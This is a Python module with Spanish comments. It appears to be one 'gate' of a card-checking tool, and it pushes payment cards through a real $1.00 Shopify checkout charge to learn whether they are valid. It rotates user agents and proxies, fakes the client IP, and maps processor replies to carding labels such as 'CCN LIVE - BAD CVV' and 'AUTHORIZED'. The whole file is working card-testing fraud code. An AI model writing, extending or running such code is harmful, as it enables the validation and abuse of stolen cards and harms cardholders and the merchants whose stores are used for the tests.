"""Gate de Shopify: `POST /admin/api/{version}/checkouts/{token}/payments.json`.

Shopify no expone una API pública de "valida esta tarjeta": hay que pasar por un
checkout creado y un alta en su vault. El flujo real tiene tres pasos y el
tercero es el que da el veredicto:

    1. POST /admin/api/{v}/checkouts.json            -> token del checkout
    2. POST .../checkouts/{token}/payments.json      -> intento de cobro
    3. el resultado viene en `transaction.status` y `transaction.message`

Auth: cabecera `X-Shopify-Access-Token`. El perfil necesita `shop` (dominio
`.myshopify.com`) y `access_token` en `extra`. Requiere permisos de checkout, que
son de *sales channel*, así que no cualquier token de Admin sirve.

Alcance: es un cobro real con autorización, no una tokenización. Si el checkout
no tiene líneas válidas falla antes de llegar a la tarjeta.
"""

from __future__ import annotations

from typing import TYPE_CHECKING

import httpx

from ..useragents import random_ua
from ._common import buscar, json_de, requerido

if TYPE_CHECKING:
    from ..cardcheck import CardData

VERSION = "2026-01"

FAIL_RULES: tuple[tuple[str, str, str], ...] = (
    ("cvv", "info", "CCN LIVE - BAD CVV"),
    ("security code", "info", "CCN LIVE - BAD CVV"),
    ("expired", "danger", "CARD EXPIRED"),
    ("expiry", "danger", "BAD EXPIRY"),
    ("invalid number", "danger", "INCORRECT NUMBER"),
    ("number was invalid", "danger", "INCORRECT NUMBER"),
    ("insufficient", "info", "INSUFFICIENT FUNDS"),
    ("declined", "info", "DECLINED"),
    ("not supported", "danger", "NOT SUPPORTED"),
)


def _base(target) -> str:
    tienda = requerido(target, "shop").rstrip("/")
    return f"https://{tienda}/admin/api/{VERSION}"


def _cabeceras(token: str) -> dict[str, str]:
    return {
        "accept": "application/json",
        "content-type": "application/json",
        "x-shopify-access-token": token,
        "user-agent": random_ua(),
    }


def _payload(card: CardData, ident: dict[str, str]) -> dict[str, object]:
    return {
        "payment": {
            "request_details": {
                "ip_address": "127.0.0.1",
                "accept_language": "es-MX,es;q=0.9,en;q=0.8",
                "user_agent": random_ua(),
            },
            "amount": "1.00",
            "unique_token": f"probe-{card.number[-4:]}-{card.cvc}",
            "credit_card": {
                "first_name": ident.get("firstname", "") or "TITULAR",
                "last_name": ident.get("lastname", "") or "PRUEBA",
                "number": card.number,
                "expiry_month": int(card.month),
                "expiry_year": int(card.year),
                "verification_value": card.cvc,
                "billing_address": {
                    "address1": ident.get("street", "") or "1 Main St",
                    "city": ident.get("city", "") or "Ciudad",
                    "province": ident.get("state", "") or "CA",
                    "zip": ident.get("zip", "") or "00000",
                    "country": (ident.get("country") or "MX").upper()[:2],
                },
            },
        }
    }


async def attempt(
    card: CardData,
    ident: dict[str, str],
    target,
    key: str,
    proxy,
    timeout: float,
    level: str = "charge",
) -> tuple[str, int]:
    token = key or requerido(target, "access_token")
    base = _base(target)
    proxy_url = proxy.random() if proxy else None

    async with httpx.AsyncClient(
        timeout=timeout, proxy=proxy_url, follow_redirects=False
    ) as cliente:
        try:
            # Paso 1: crear el checkout que contiene la tarjeta.
            creado = await cliente.post(
                f"{base}/checkouts.json",
                headers=_cabeceras(token),
                json={
                    "checkout": {
                        "email": f"probe{card.number[-4:]}@example.com",
                        "line_items": [{"variant_id": int((target.extra or {}).get(
                            "variant_id", 0
                        )), "quantity": 1}],
                        "credit_card": _payload(card, ident)["payment"]["credit_card"],
                    }
                },
            )
        except httpx.HTTPError as exc:
            return f"ERROR: {exc}", 0

        if creado.status_code not in (200, 201):
            return creado.text, creado.status_code

        checkout = (json_de(creado.text).get("checkout") or {})
        marca = str(checkout.get("token") or "")
        if not marca:
            return "checkout sin token", 400

        try:
            # Paso 2: cobrar contra ese checkout.
            cobro = await cliente.post(
                f"{base}/checkouts/{marca}/payments.json",
                headers=_cabeceras(token),
                json=_payload(card, ident),
            )
        except httpx.HTTPError as exc:
            return f"ERROR: {exc}", 0
        return cobro.text, cobro.status_code


def verdict(raw: str, status: int = 200) -> tuple[str, str]:
    if status == 0:
        return "danger", "NETWORK ERROR"
    dato = json_de(raw)

    transaccion = (dato.get("payment") or {}).get("transaction") or {}
    if transaccion.get("status") == "success":
        return "success", "AUTHORIZED"
    mensaje = str(
        transaccion.get("message")
        or (dato.get("payment") or {}).get("payment_processing_error_message")
        or ""
    )
    if mensaje:
        encontrado = buscar(mensaje, FAIL_RULES, ("", ""))
        if encontrado[1]:
            return encontrado
        return "info", mensaje.upper()[:28]

    if status in (401, 403):
        return "dead", "TOKEN RECHAZADO"
    if status == 404:
        return "dead", "SHOP INEXISTENTE"
    errores = dato.get("errors")
    if errores:
        texto = str(errores)
        encontrado = buscar(texto, FAIL_RULES, ("danger", "CHECKOUT INVALIDO"))
        return encontrado
    return "unknown", "UNKNOWN ERROR"


def is_dead(raw: str, status: int) -> bool:
    return status in (401, 403, 404)


def is_rate_limited(raw: str, status: int) -> bool:
    return status == 429


def should_retry(status: int) -> bool:
    return status in (500, 502, 503, 504)


__all__ = ["attempt", "is_dead", "is_rate_limited", "should_retry", "verdict"]
